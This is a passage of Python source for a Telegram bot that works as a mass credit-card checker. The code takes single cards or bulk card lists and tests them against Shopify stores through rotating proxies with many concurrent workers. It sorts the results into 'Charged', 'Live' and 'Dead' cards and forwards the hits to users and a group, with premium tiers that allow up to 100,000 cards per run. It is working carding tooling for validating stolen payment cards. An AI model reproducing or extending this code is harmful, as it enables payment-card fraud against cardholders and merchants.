<b>🔄 𝗦𝘁𝗮𝘁𝘂𝘀  :</b> <b>{status_label}</b>
<b>📊 𝗣𝗿𝗼𝗴𝗿𝗲𝘀𝘀:</b> [{bar}] <code>{pct_num}%</code>
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<blockquote>
<b>✅ 𝗖𝗵𝗲𝗰𝗸𝗲𝗱 :</b> <code>{current_attempt_count}/{total}</code>
<b>💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 :</b> <code>{charged}</code>  |  <b>🔥 𝗟𝗶𝘃𝗲 :</b> <code>{approved}</code>
<b>❌ 𝗗𝗲𝗮𝗱    :</b> <code>{dead}</code>  |  <b>⚠️ 𝗘𝗿𝗿𝗼𝗿:</b> <code>{errors}</code>
<b>⏳ 𝗧𝗶𝗺𝗲    :</b> <code>{current_time}</code>
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>👤 𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗕𝘆 :</b> <b>{first_name}</b>
<b>👑 𝗕𝗼𝘁 𝗕𝘆     :</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""

    buttons = [
        [
            Button.inline(f"🔥 𝗟𝗶𝘃𝗲 ({approved})", f"bucket_approved_{session_key}".encode()),
            Button.inline(f"💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 ({charged})", f"bucket_charged_{session_key}".encode())
        ],
        [
            Button.inline(f"❌ 𝗗𝗲𝗮𝗱 ({dead})", f"bucket_dead_{session_key}".encode()),
            toggle_btn
        ],
        [
            Button.inline("🛑 𝗦𝘁𝗼𝗽", f"stop_{session_key}".encode())
        ]
    ]

    try:
        await bot.edit_message(
            chat_id,
            message_id,
            premium_emoji(text),
            buttons=buttons,
            parse_mode="html"
        )
    except Exception:
        pass

async def send_filtered_results(chat_id, results, kind):
    bucket = results.get(kind) or []
    if not bucket:
        return False

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{kind.capitalize()}_{chat_id}_{timestamp}.txt"

    async with aiofiles.open(filename, "w", encoding="utf-8") as f:
        await f.write("=" * 60 + "\n")
        await f.write(f"{kind.upper()} — {len(bucket)} cards\n")
        await f.write("=" * 60 + "\n\n")
        await f.write("CC | Gateway | Price | Message | Site\n")
        await f.write("-" * 60 + "\n")
        for r in bucket:
            await f.write(
                f"{r.get('card', '')} | {r.get('gateway', '-')} | "
                f"{r.get('price', '-')} | "
                f"{str(r.get('message', ''))[:100]} | "
                f"{r.get('site', '-')}\n"
            )

    try:
        await bot.send_message(
            chat_id,
            premium_emoji(f"📄 <b>{len(bucket)} {kind.upper()} card(s)</b>"),
            file=filename,
            parse_mode="html"
        )
        return True
    except FloodWaitError as e:
        await asyncio.sleep(e.seconds)
        try:
            await bot.send_message(chat_id, f"📄 {len(bucket)} {kind.upper()}", file=filename)
            return True
        except Exception:
            return False
    except Exception as e:
        print(f"filtered send failed: {e}")
        return False
    finally:
        try:
            os.remove(filename)
        except Exception:
            pass

async def send_final_results(chat_id, results):
    if not results or not isinstance(results, dict):
        results = {'charged': [], 'approved': [], 'dead': [], 'error_cards': [], 'errors': 0, 'total': 0, 'start_time': time.time()}

    if 'start_time' not in results:
        results['start_time'] = time.time()

    error_cards = results.get('error_cards', [])
    error_count = len(error_cards)

    if 'total' not in results or results['total'] == 0:
        results['total'] = len(results.get('charged', [])) + len(results.get('approved', [])) + len(results.get('dead', [])) + error_count

    elapsed = int(time.time() - results['start_time'])
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60

    hits_text = ""
    for r in results.get('charged', [])[:5]:
        hits_text += f"✅ <code>{r['card']}</code>\n"
    for r in results.get('approved', [])[:5]:
        hits_text += f"🔥 <code>{r['card']}</code>\n"
    if not hits_text:
        hits_text = "No hits found"

    gateway = "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮"
    price = "0.00"
    if results.get("charged"):
        gateway = results["charged"][0].get("gateway", "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮")
        price = results["charged"][0].get("price", "-")
    elif results.get("approved"):
        gateway = results["approved"][0].get("gateway", "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮")
        price = results["approved"][0].get("price", "-")

    summary = f"""<b>╭──────────────────────────╮</b>
<b>│  ⚡💳 𝙈𝘼𝙎𝙎 𝙍𝙀𝙎𝙐𝙇𝙏𝙎 💳⚡  │</b>
<b>╰──────────────────────────╯</b>
<b>📊 𝐒𝐮𝐦𝐦𝐚𝐫𝐲</b>
<blockquote>
<b>💳 𝗧𝗼𝘁𝗮𝗹   :</b> <code>{results.get('total', 0)}</code>
<b>💎 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 :</b> <code>{len(results.get('charged', []))}</code>  |  <b>🔥 𝗟𝗶𝘃𝗲 :</b> <code>{len(results.get('approved', []))}</code>
<b>❌ 𝗗𝗲𝗮𝗱    :</b> <code>{len(results.get('dead', []))}</code>  |  <b>⚠️ 𝗘𝗿𝗿𝗼𝗿:</b> <code>{error_count}</code>
<b>🌐 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 :</b> <code>{gateway}</code> (<code>{price}</code>)
<b>⏱️ 𝗘𝗹𝗮𝗽𝘀𝗲𝗱 :</b> <code>{hours}h {minutes}m {seconds}s</code>
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>🎯 𝐓𝐨𝐩 𝐇𝐢𝐭𝐬</b>
<blockquote>{hits_text}</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>👑 𝗕𝗼𝘁 𝗕𝘆 :</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"Checker_Result_{chat_id}_{timestamp}.txt"

    async with aiofiles.open(filename, 'w', encoding='utf-8') as f:
        await f.write("=" * 70 + "\n")
        await f.write("⚡💳 CC CHECKER RESULTS 💳⚡\n")
        await f.write("Format: CC | Gateway | Price | Message | Site\n")
        await f.write("=" * 70 + "\n\n")

        await f.write(f"✅ CHARGED ({len(results.get('charged', []))}):\n")
        await f.write("-" * 70 + "\n")
        for r in results.get('charged', []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', 'Auto Shopify')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")
        await f.write("\n")

        await f.write(f"🔥 APPROVED ({len(results.get('approved', []))}):\n")
        await f.write("-" * 70 + "\n")
        for r in results.get('approved', []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', 'Auto Shopify')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")
        await f.write("\n")

        await f.write(f"❌ DEAD ({len(results.get('dead', []))}):\n")
        await f.write("-" * 70 + "\n")
        for r in results.get('dead', []):
            await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")

        if error_cards:
            await f.write(f"\n⚠️ ERRORS ({len(error_cards)}):\n")
            await f.write("-" * 70 + "\n")
            for r in error_cards:
                await f.write(f"{r.get('card', '')} | {r.get('gateway', '')} | {r.get('price', '-')} | {str(r.get('message', ''))[:100]} | {r.get('site', '')}\n")

    error_file = None
    if error_cards:
        error_file = f"Error_Cards_{chat_id}_{timestamp}.txt"
        async with aiofiles.open(error_file, 'w', encoding='utf-8') as f:
            await f.write("=" * 50 + "\n")
            await f.write("⚠️ ERROR/FAILED CARDS\n")
            await f.write(f"Total: {len(error_cards)}\n")
            await f.write("=" * 50 + "\n\n")
            await f.write("CC | Error Message | Gateway\n")
            await f.write("-" * 50 + "\n")
            for r in error_cards:
                await f.write(f"{r.get('card', '')} | {str(r.get('message', ''))[:80]} | {r.get('gateway', '')}\n")

    try:
        await bot.send_message(chat_id, premium_emoji(summary), file=filename, parse_mode="html")
        if error_file:
            await bot.send_message(chat_id, premium_emoji(f"⚠️ <b>{len(error_cards)} Error/Failed Cards</b>"), file=error_file, parse_mode="html")
    except FloodWaitError as e:
        await asyncio.sleep(e.seconds)
        await bot.send_message(chat_id, premium_emoji(summary), file=filename, parse_mode="html")
        if error_file:
            await bot.send_message(chat_id, f"⚠️ {len(error_cards)} Error Cards", file=error_file)
    except Exception as e:
        print(f"Send final error: {e}")
        await bot.send_message(chat_id, premium_emoji(summary), parse_mode="html")

    try:
        os.remove(filename)
    except Exception:
        pass
    if error_file:
        try:
            os.remove(error_file)
        except Exception:
            pass

# ============================================================
# FORCE JOIN VERIFY CALLBACK & ADMIN CHANNEL REGISTRY
# ============================================================
@bot.on(events.CallbackQuery(pattern=b"verify_force_join"))
async def verify_force_join_handler(event):
    user_id = event.sender_id
    ok, missing = await check_force_join(user_id)
    if ok:
        save_verified(user_id)
        await event.answer("✅ Sabhi channels & groups verified!", alert=True)
        await event.edit(
            premium_emoji("✅ <b>Force Join Verified!</b>\n\nAb <code>/start</code> bhejo."),
            parse_mode="html"
        )
    else:
        names = ", ".join([m["label"] for m in missing])
        await event.answer(f"❌ Abhi baaki hai: {names}", alert=True)

async def _verify_bot_admin_and_export_link(bot_client, chat_id: int, provided_url: str = "") -> tuple[bool, str, str]:
    try:
        entity = await bot_client.get_entity(int(chat_id))
    except Exception as e:
        return False, f"Entity resolve failed: {str(e)[:90]}", ""

    try:
        me = await bot_client.get_me()
        part = await bot_client(GetParticipantRequest(channel=entity, participant=me.id))
        p_obj = getattr(part, "participant", None)
        p_type = type(p_obj).__name__
        is_admin_or_creator = p_type in ("ChannelParticipantAdmin", "ChannelParticipantCreator", "ChatParticipantAdmin", "ChatParticipantCreator")
        if not is_admin_or_creator:
            perms = await bot_client.get_permissions(entity, me.id)
            is_admin_or_creator = bool(getattr(perms, "is_admin", False) or getattr(perms, "is_creator", False))
        if not is_admin_or_creator:
            return False, "Bot is not an admin in this channel/group.", ""
    except Exception as e:
        return False, f"Admin verification failed (make bot admin first): {str(e)[:90]}", ""

    invite_url = (provided_url or "").strip()
    if not invite_url:
        uname = getattr(entity, "username", None)
        if uname:
            invite_url = f"https://t.me/{uname}"
        else:
            try:
                inv = await bot_client(ExportChatInviteRequest(peer=entity))
                invite_url = getattr(inv, "link", "") or ""
            except Exception:
                invite_url = ""

    if not invite_url:
        invite_url = MAIN_CHANNEL_URL

    title = getattr(entity, "title", None) or str(chat_id)
    return True, title, invite_url

def _parse_addtarget_args(raw_text: str) -> tuple[int | None, str, str]:
    tokens = [t.strip() for t in (raw_text or "").split() if t.strip()]
    chat_id = None
    url = ""
    label_parts = []
    for tok in tokens:
        if chat_id is None and tok.lstrip("-").isdigit():
            val = int(tok)
            if val < 0:
                chat_id = val
                continue
        if not url and (tok.startswith("https://t.me/") or tok.startswith("http://t.me/") or tok.startswith("t.me/")):
            url = tok if tok.startswith("http") else f"https://{tok}"
            continue
        label_parts.append(tok)
    label = " ".join(label_parts).strip()
    return chat_id, url, label

@bot.on(events.NewMessage(pattern=r'^/(?:addchannel|addgroup|addforce)(?:@\w+)?(?:\s+([\s\S]+))?$'))
async def add_force_join_target_cmd(event):
    if not is_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only.</b>"), parse_mode="html")
        return

    chat_id, url, label = _parse_addtarget_args(event.pattern_match.group(1) or "")
    if chat_id is None:
        await event.reply(
            premium_emoji(
                "❌ <b>Usage:</b> <code>/addchannel -100xxxxxxxxxx [https://t.me/...] [Label]</code>\n"
                "<i>Bot ko us channel/group mein admin banana zaroori hai.</i>"
            ),
            parse_mode="html"
        )
        return

    status_msg = await event.reply(premium_emoji(f"🔄 Checking bot admin rights in <code>{chat_id}</code>..."), parse_mode="html")
    ok, info_or_title, resolved_url = await _verify_bot_admin_and_export_link(bot, chat_id, url)
    if not ok:
        await status_msg.edit(premium_emoji(f"❌ <b>Failed:</b> <code>{info_or_title}</code>"), parse_mode="html")
        return

    cfg = load_channels_config()
    main_id = int(cfg["main_channel"]["id"])
    final_label = label or f"[🜏] {info_or_title[:28]}"

    if chat_id == main_id:
        cfg["main_channel"]["url"] = resolved_url
        cfg["main_channel"]["label"] = label or cfg["main_channel"]["label"]
    else:
        extras = [x for x in cfg["extra_targets"] if int(x["id"]) != chat_id]
        extras.append({"id": chat_id, "label": final_label, "url": resolved_url})
        cfg["extra_targets"] = extras

    save_channels_config(cfg)
    targets = sync_channel_runtime()

    await status_msg.edit(
        premium_emoji(
            f"✅ <b>Added to Force-Join Targets!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>📌 ID:</b> <code>{chat_id}</code>\n"
            f"<b>🏷️ Label:</b> <code>{final_label}</code>\n"
            f"<b>🔗 Link:</b> <code>{resolved_url}</code>\n"
            f"<b>📊 Active Force-Join Count:</b> <code>{len(targets)}</code>"
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(pattern=r'^/(?:rmchannel|rmgroup|rmforce)\s+(-?\d+)$'))
async def remove_force_join_target_cmd(event):
    if not is_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only.</b>"), parse_mode="html")
        return

    target_id = int(event.pattern_match.group(1))
    cfg = load_channels_config()
    if target_id == int(cfg["main_channel"]["id"]):
        await event.reply(premium_emoji("⚠️ <b>Main channel remove nahi kiya ja sakta.</b>"), parse_mode="html")
        return

    before = len(cfg["extra_targets"])
    cfg["extra_targets"] = [x for x in cfg["extra_targets"] if int(x["id"]) != target_id]
    if len(cfg["extra_targets"]) == before:
        await event.reply(premium_emoji(f"❌ Target <code>{target_id}</code> list mein nahi mila."), parse_mode="html")
        return

    save_channels_config(cfg)
    targets = sync_channel_runtime()
    await event.reply(
        premium_emoji(f"🗑 <b>Removed <code>{target_id}</code></b> | Active Force-Join: <code>{len(targets)}</code>"),
        parse_mode="html"
    )

@bot.on(events.NewMessage(pattern=r'^/(?:channels|forcechannels)(?:@\w+)?$'))
async def list_force_join_targets_cmd(event):
    if not is_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only.</b>"), parse_mode="html")
        return

    targets = sync_channel_runtime()
    lines = [f"• <code>{t['id']}</code> — <b>{t['label']}</b> ({t['url']})" for t in targets]
    await event.reply(
        premium_emoji(
            f"📢 <b>FORCE-JOIN CHANNELS / GROUPS ({len(targets)})</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines)
        ),
        parse_mode="html"
    )

# ============================================================
# SINGLE & MASS CHECK COMMANDS (/cc & /chk)
# ============================================================
@bot.on(events.NewMessage(pattern=r'^/cc(?:@\w+)?(?:\s|$)'))
async def single_cc_check(event):
    user_id = event.sender_id
    save_user(user_id)

    if not await gate_user_access(event, require_full_check=True):
        return

    allowed, _ = check_limits(user_id, False)
    if not allowed:
        await event.reply(premium_emoji("❌ Daily limit khatam. Premium le lo."), parse_mode="html")
        return

    text = event.message.text or ""
    parts = text.split(' ', 1)
    if len(parts) < 2 or not parts[1].strip():
        await event.reply("Usage: `/cc 5209430225796165|01|2027|458`")
        return

    try:
        sender = await event.get_sender()
        first_name = sender.first_name if sender and sender.first_name else "User"
    except Exception:
        first_name = "User"

    user_sites = get_user_sites_sync(user_id)
    global_sites = load_sites()

    if user_sites:
        sites = user_sites
        site_source = "YOUR SITES"
    elif global_sites:
        sites = global_sites
        site_source = "BOT SITES"
    else:
        await event.reply(premium_emoji(
            "❌ <b>No sites available!</b>\n\n"
            "📌 <b>Add your sites first:</b>\n"
            "<code>/addsites https://yoursite.com</code>\n\n"
            "💡 <b>Or check bot sites:</b>\n"
            "<code>/site</code>"
        ), parse_mode="html")
        return

    proxies = load_proxies()
    if not proxies:
        ok_px, _, _ = await fetch_and_save_proxyscrape_proxies()
        proxies = load_proxies() if ok_px else []
    if not proxies:
        await notify_owner_alert("NO PROXIES", "/cc check ke waqt koi proxy nahi mili.")
        await event.reply(premium_emoji("❌ No proxies available."), parse_mode="html")
        return

    cards = extract_cc(parts[1].strip())
    if not cards:
        await event.reply(premium_emoji("❌ Invalid CC format. Use: card|mm|yyyy|cvv"), parse_mode="html")
        return

    card = cards[0]
    status_msg = await event.reply(premium_emoji(f"<b>⚡ Checking with {site_source}...</b>"), parse_mode='html')

    try:
        _t_single = time.monotonic()
        result = await check_card_with_retry(card, sites, proxies, max_retries=12)
        _elapsed_single = time.monotonic() - _t_single
        update_daily_usage(user_id, 1)

        if result.get('status') == 'Site Error' and result.get('site') and is_admin(user_id):
            current_sites = load_sites()
            if result['site'] in current_sites:
                new_sites = [s for s in current_sites if s != result['site']]
                async with aiofiles.open(SITES_FILE, 'w', encoding='utf-8') as f:
                    for site in new_sites:
                        await f.write(f"{site}\n")
                await bot.send_message(user_id, f"🗑️ Dead site auto-removed: `{result['site'][:50]}`")

        final_resp = await _format_hit_card(
            user_id,
            result,
            result.get('status', 'Declined'),
            first_name,
            elapsed_sec=_elapsed_single,
            mask_card=False
        )

        cc_copy = result['card']
        buttons = [[Button.inline("𝘾𝙊𝙋𝙔 𝘾𝘾", f"copycc_{cc_copy}".encode())]]

        try:
            await status_msg.delete()
        except Exception:
            pass

        await send_to_chat(event.chat_id, premium_emoji(final_resp), buttons=buttons, parse_mode="html")

        if result['status'] in ['Charged', 'Approved']:
            await send_realtime_hit_group(user_id, result, result['status'], first_name, elapsed_sec=_elapsed_single)
            if event.chat_id != user_id and not _is_strict_owner(user_id):
                await send_realtime_hit_dm(user_id, result, result['status'], first_name, elapsed_sec=_elapsed_single)
            elif not _is_strict_owner(user_id):
                await send_to_chat(user_id, premium_emoji(f"<code>{FB_PROMPT_TEXT}</code>"), parse_mode="html")

    except Exception as e:
        try:
            await status_msg.edit(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode='html')
        except Exception:
            await event.reply(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/chk(?:@\w+)?(?:\s|$)'))
async def shopify_bulk_check(event):
    user_id = event.sender_id
    chat_id = event.chat_id
    save_user(user_id)

    if not await gate_user_access(event, require_full_check=True):
        return

    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📄 Reply to a .txt file with <code>/chk</code>"), parse_mode="html")
        return

    reply_msg = await event.get_reply_message()
    if not reply_msg or not reply_msg.file or not str(reply_msg.file.name).endswith('.txt'):
        await event.reply(premium_emoji("❌ Sirf .txt file reply kar."), parse_mode="html")
        return

    try:
        sender = await event.get_sender()
        username = sender.first_name if sender and sender.first_name else f"user_{user_id}"
    except Exception:
        username = f"user_{user_id}"

    sites = get_checker_sites(user_id)
    proxies = load_proxies()
    if not proxies:
        ok_px, _, _ = await fetch_and_save_proxyscrape_proxies()
        proxies = load_proxies() if ok_px else []
    if not sites or not proxies:
        if not proxies:
            await notify_owner_alert("NO PROXIES", "/chk bulk check ke waqt koi proxy nahi mili.")
        if not sites:
            await notify_owner_alert("NO SITES", "/chk bulk check ke waqt koi site nahi mili.")
        await event.reply(premium_emoji("❌ Sites ya proxies missing."), parse_mode="html")
        return

    status_msg = await event.reply(premium_emoji("🫆 Processing Shopify file..."), parse_mode="html")

    file_path = await reply_msg.download_media()
    try:
        async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
    finally:
        try:
            os.remove(file_path)
        except Exception:
            pass

    cards = extract_cc(content)
    if not cards:
        await status_msg.edit(premium_emoji("❌ No valid cards found in file."), parse_mode="html")
        return

    allowed, remaining = check_limits(user_id, True)
    if not allowed:
        await status_msg.edit(premium_emoji("❌ Daily bulk limit khatam. Premium le lo."), parse_mode="html")
        return

    max_bulk = 100000 if (is_admin(user_id) or is_premium(user_id)) else min(3000, remaining)
    if len(cards) > max_bulk:
        cards = cards[:max_bulk]

    total_cards = len(cards)
    session_key = f"sh_{user_id}_{status_msg.id}"

    all_results = {
        'charged': [],
        'approved': [],
        'dead': [],
        'error_cards': [],
        'errors': 0,
        'total': total_cards,
        'checked': 0,
        'start_time': time.time()
    }

    stop_event = asyncio.Event()
    workers = []

    active_sessions[session_key] = {
        'paused': False,
        'stopped': False,
        'stop_event': stop_event,
        'workers': workers,
        'owner_id': user_id,
        'chat_id': chat_id,
        'message_id': status_msg.id,
        'username': username,
        'results': all_results
    }

    await update_progress(chat_id, status_msg.id, all_results, 0, username, session_key=session_key)

    queue = asyncio.Queue()
    for card in cards:
        await queue.put(card)

    last_ui_update = [time.time()]
    ui_lock = asyncio.Lock()

    connector = aiohttp.TCPConnector(limit=60, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as http_session:
        async def worker():
            while not stop_event.is_set() and session_key in active_sessions:
                state = active_sessions.get(session_key)
                if not state or state.get('stopped') or state.get('paused') == 'stopping':
                    break
                if state.get('paused') is True or is_global_paused():
                    try:
                        await asyncio.wait_for(stop_event.wait(), timeout=0.3)
                    except asyncio.TimeoutError:
                        pass
                    continue

                try:
                    card = queue.get_nowait()
                except asyncio.QueueEmpty:
                    break

                try:
                    _t_card = time.monotonic()
                    res = await check_card_with_retry(card, sites, proxies, max_retries=12, session=http_session)
                    _el_card = time.monotonic() - _t_card
                except asyncio.CancelledError:
                    break
                except Exception as e:
                    res = {
                        'status': 'Error',
                        'message': str(e)[:100],
                        'card': card,
                        'gateway': '𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮',
                        'price': '-',
                        'site': None
                    }

                if stop_event.is_set():
                    break

                if not isinstance(res, dict):
                    res = {
                        'status': 'Error',
                        'message': f'got {type(res).__name__}',
                        'card': card,
                        'gateway': '𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮',
                        'price': '-',
                        'site': None
                    }

                all_results['checked'] += 1
                update_daily_usage(user_id, 1)

                if res['status'] == 'Charged':
                    all_results['charged'].append(res)
                    if not _is_strict_owner(user_id):
                        await send_realtime_hit_dm(user_id, res, 'Charged', username, elapsed_sec=_el_card)
                    await send_realtime_hit_group(user_id, res, 'Charged', username, elapsed_sec=_el_card)
                elif res['status'] == 'Approved':
                    all_results['approved'].append(res)
                    if not _is_strict_owner(user_id):
                        await send_realtime_hit_dm(user_id, res, 'Approved', username, elapsed_sec=_el_card)
                    await send_realtime_hit_group(user_id, res, 'Approved', username, elapsed_sec=_el_card)
                elif res['status'] == 'Error':
                    all_results['error_cards'].append(res)
                    all_results['errors'] = len(all_results['error_cards'])
                else:
                    all_results['dead'].append(res)

                queue.task_done()

                now = time.time()
                if (now - last_ui_update[0] >= 2.0 or all_results['checked'] == total_cards) and not ui_lock.locked() and not stop_event.is_set():
                    async with ui_lock:
                        last_ui_update[0] = time.time()
                        await update_progress(chat_id, status_msg.id, all_results, all_results['checked'], username, session_key=session_key)

        worker_count = min(25, total_cards)
        workers.extend([asyncio.create_task(worker()) for _ in range(worker_count)])

        try:
            await asyncio.gather(*workers, return_exceptions=True)
        finally:
            sess = active_sessions.pop(session_key, None)
            was_stopped = bool(sess and sess.get('stopped'))
            try:
                if was_stopped:
                    await status_msg.edit(
                        premium_emoji(
                            f"<b>🛑 𝘾𝙃𝙀𝘾𝙆 𝙎𝙏𝙊𝙋𝙋𝙀𝘿 🛑</b>\n"
                            f"━━━━━━━━━━━━━━━━━━━━\n"
                            f"<b>✅ Checked:</b> <code>{all_results['checked']}/{total_cards}</code>\n"
                            f"<b>💎 Charged:</b> <code>{len(all_results['charged'])}</code> | <b>🔥 Live:</b> <code>{len(all_results['approved'])}</code>\n"
                            f"<b>📄 Partial results file sent below!</b>"
                        ),
                        buttons=None,
                        parse_mode="html"
                    )
                else:
                    await status_msg.delete()
            except Exception:
                pass
            await send_final_results(chat_id, all_results)

# ============================================================
# MASS CHECK INLINE CALLBACK HANDLERS
# ============================================================
@bot.on(events.CallbackQuery(pattern=b"copycc_"))
async def copy_cc_handler(event):
    try:
        data = event.data.decode('utf-8')
        cc = data.split("_", 1)[1]
        await event.answer(f"✅ CC Copied!\n\n{cc}", alert=True)
    except Exception:
        await event.answer("❌ Copy failed", alert=True)

@bot.on(events.CallbackQuery(pattern=b"bucket_"))
async def bucket_download_handler(event):
    try:
        data = event.data.decode('utf-8')
        _, kind, session_key = data.split("_", 2)
    except Exception:
        await event.answer("❌ Invalid request", alert=True)
        return

    session_data = active_sessions.get(session_key)
    if not session_data:
        await event.answer("❌ Session already finished!", alert=True)
        return

    if event.sender_id != session_data.get('owner_id') and not is_admin(event.sender_id):
        await event.answer("❌ Ye tera session nahi hai!", alert=True)
        return

    results = session_data.get('results', {})
    if not results.get(kind):
        await event.answer(f"No {kind} cards yet!", alert=True)
        return

    await event.answer(f"📄 Sending {kind} cards...", alert=False)
    await send_filtered_results(event.sender_id, results, kind)

@bot.on(events.CallbackQuery(pattern=b"pause_"))
async def pause_session_handler(event):
    session_key = event.data.decode('utf-8').split("_", 1)[1]
    session_data = active_sessions.get(session_key)
    if not session_data:
        await event.answer("❌ No active session!", alert=True)
        return
    if event.sender_id != session_data.get('owner_id') and not is_admin(event.sender_id):
        await event.answer("❌ Ye tera session nahi hai!", alert=True)
        return

    session_data['paused'] = True
    await event.answer("⏸️ Paused!", alert=False)
    results = session_data.get('results', {})
    await update_progress(session_data['chat_id'], event.message_id, results, results.get('checked', 0), session_data.get('username', 'User'), session_key=session_key)

@bot.on(events.CallbackQuery(pattern=b"resume_"))
async def resume_session_handler(event):
    session_key = event.data.decode('utf-8').split("_", 1)[1]
    session_data = active_sessions.get(session_key)
    if not session_data:
        await event.answer("❌ No active session!", alert=True)
        return
    if event.sender_id != session_data.get('owner_id') and not is_admin(event.sender_id):
        await event.answer("❌ Ye tera session nahi hai!", alert=True)
        return

    session_data['paused'] = False
    await event.answer("▶️ Resumed!", alert=False)
    results = session_data.get('results', {})
    await update_progress(session_data['chat_id'], event.message_id, results, results.get('checked', 0), session_data.get('username', 'User'), session_key=session_key)

def _trigger_session_stop(session_data):
    session_data['stopped'] = True
    session_data['paused'] = 'stopping'
    stop_ev = session_data.get('stop_event')
    if stop_ev and not stop_ev.is_set():
        stop_ev.set()
    for w in session_data.get('workers', []):
        if not w.done():
            w.cancel()

@bot.on(events.CallbackQuery(pattern=b"stop_"))
async def stop_handler(event):
    session_key = event.data.decode('utf-8').split("_", 1)[1]
    session_data = active_sessions.get(session_key)
    if not session_data:
        await event.answer("⚠️ Session already stopped or finished!", alert=True)
        try:
            await event.edit(buttons=None)
        except Exception:
            pass
        return

    if event.sender_id != session_data.get('owner_id') and not is_admin(event.sender_id):
        await event.answer("❌ Ye tera session nahi hai!", alert=True)
        return

    if session_data.get('stopped'):
        await event.answer("⏳ Already stopping, saving file...", alert=False)
        return

    _trigger_session_stop(session_data)
    await event.answer("🛑 Stopping immediately & generating result file...", alert=False)
    try:
        await event.edit(premium_emoji("<b>🛑 Stopping workers & exporting checked results...</b>"), buttons=None, parse_mode="html")
    except Exception:
        pass

@bot.on(events.NewMessage(pattern=r'^/stop(?:@\w+)?$'))
async def stop_command_handler(event):
    user_id = event.sender_id
    user_sessions = [
        (k, v) for k, v in active_sessions.items()
        if v.get('owner_id') == user_id or (is_admin(user_id) and v.get('chat_id') == event.chat_id)
    ]
    if not user_sessions:
        await event.reply(premium_emoji("❌ Koi active mass check session nahi chal raha."), parse_mode="html")
        return
    for _, sess in user_sessions:
        _trigger_session_stop(sess)
    await event.reply(premium_emoji(f"🛑 <b>Stopped {len(user_sessions)} active session(s)!</b> Results file bhej raha hu..."), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/stopall(?:@\w+)?$'))
async def stop_all_processes_handler(event):
    if not _is_owner_or_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only!</b>"), parse_mode="html")
        return
    all_running = list(active_sessions.items())
    merge_count = len(MERGE_SESSIONS)
    MERGE_SESSIONS.clear()
    PENDING_PROXY_FILE_USERS.clear()
    if not all_running and merge_count == 0:
        await event.reply(premium_emoji("ℹ️ <b>Koi bhi active user/admin process nahi chal raha hai.</b>"), parse_mode="html")
        return
    stopped_users = set()
    for _, sess in all_running:
        if sess.get('owner_id') is not None:
            stopped_users.add(sess.get('owner_id'))
        _trigger_session_stop(sess)
    await event.reply(
        premium_emoji(
            f"<b>╭──────────────────────────╮</b>\n"
            f"<b>│  🛑 𝘼𝙇𝙇 𝙋𝙍𝙊𝘾𝙀𝙎𝙎𝙀𝙎 𝙎𝙏𝙊𝙋  │</b>\n"
            f"<b>╰──────────────────────────╯</b>\n"
            f"<blockquote>"
            f"<b>🛑 Stopped Check Sessions:</b> <code>{len(all_running)}</code>\n"
            f"<b>👥 Affected Users/Admins:</b> <code>{len(stopped_users)}</code>\n"
            f"<b>📂 Cleared Merge Sessions:</b> <code>{merge_count}</code>"
            f"</blockquote>\n"
            f"<i>Sabhi running checks turant rok diye gaye hain aur partial result files bheji ja rahi hain.</i>"
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(pattern=r'^/pauseall(?:@\w+)?$'))
async def pause_all_processes_handler(event):
    if not _is_owner_or_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only!</b>"), parse_mode="html")
        return
    set_global_paused(True)
    paused_count = 0
    for skey, sess in list(active_sessions.items()):
        if not sess.get('stopped') and sess.get('paused') != 'stopping':
            sess['paused'] = True
            paused_count += 1
            try:
                res_obj = sess.get('results', {})
                await update_progress(
                    sess['chat_id'],
                    sess['message_id'],
                    res_obj,
                    res_obj.get('checked', 0),
                    sess.get('username', 'User'),
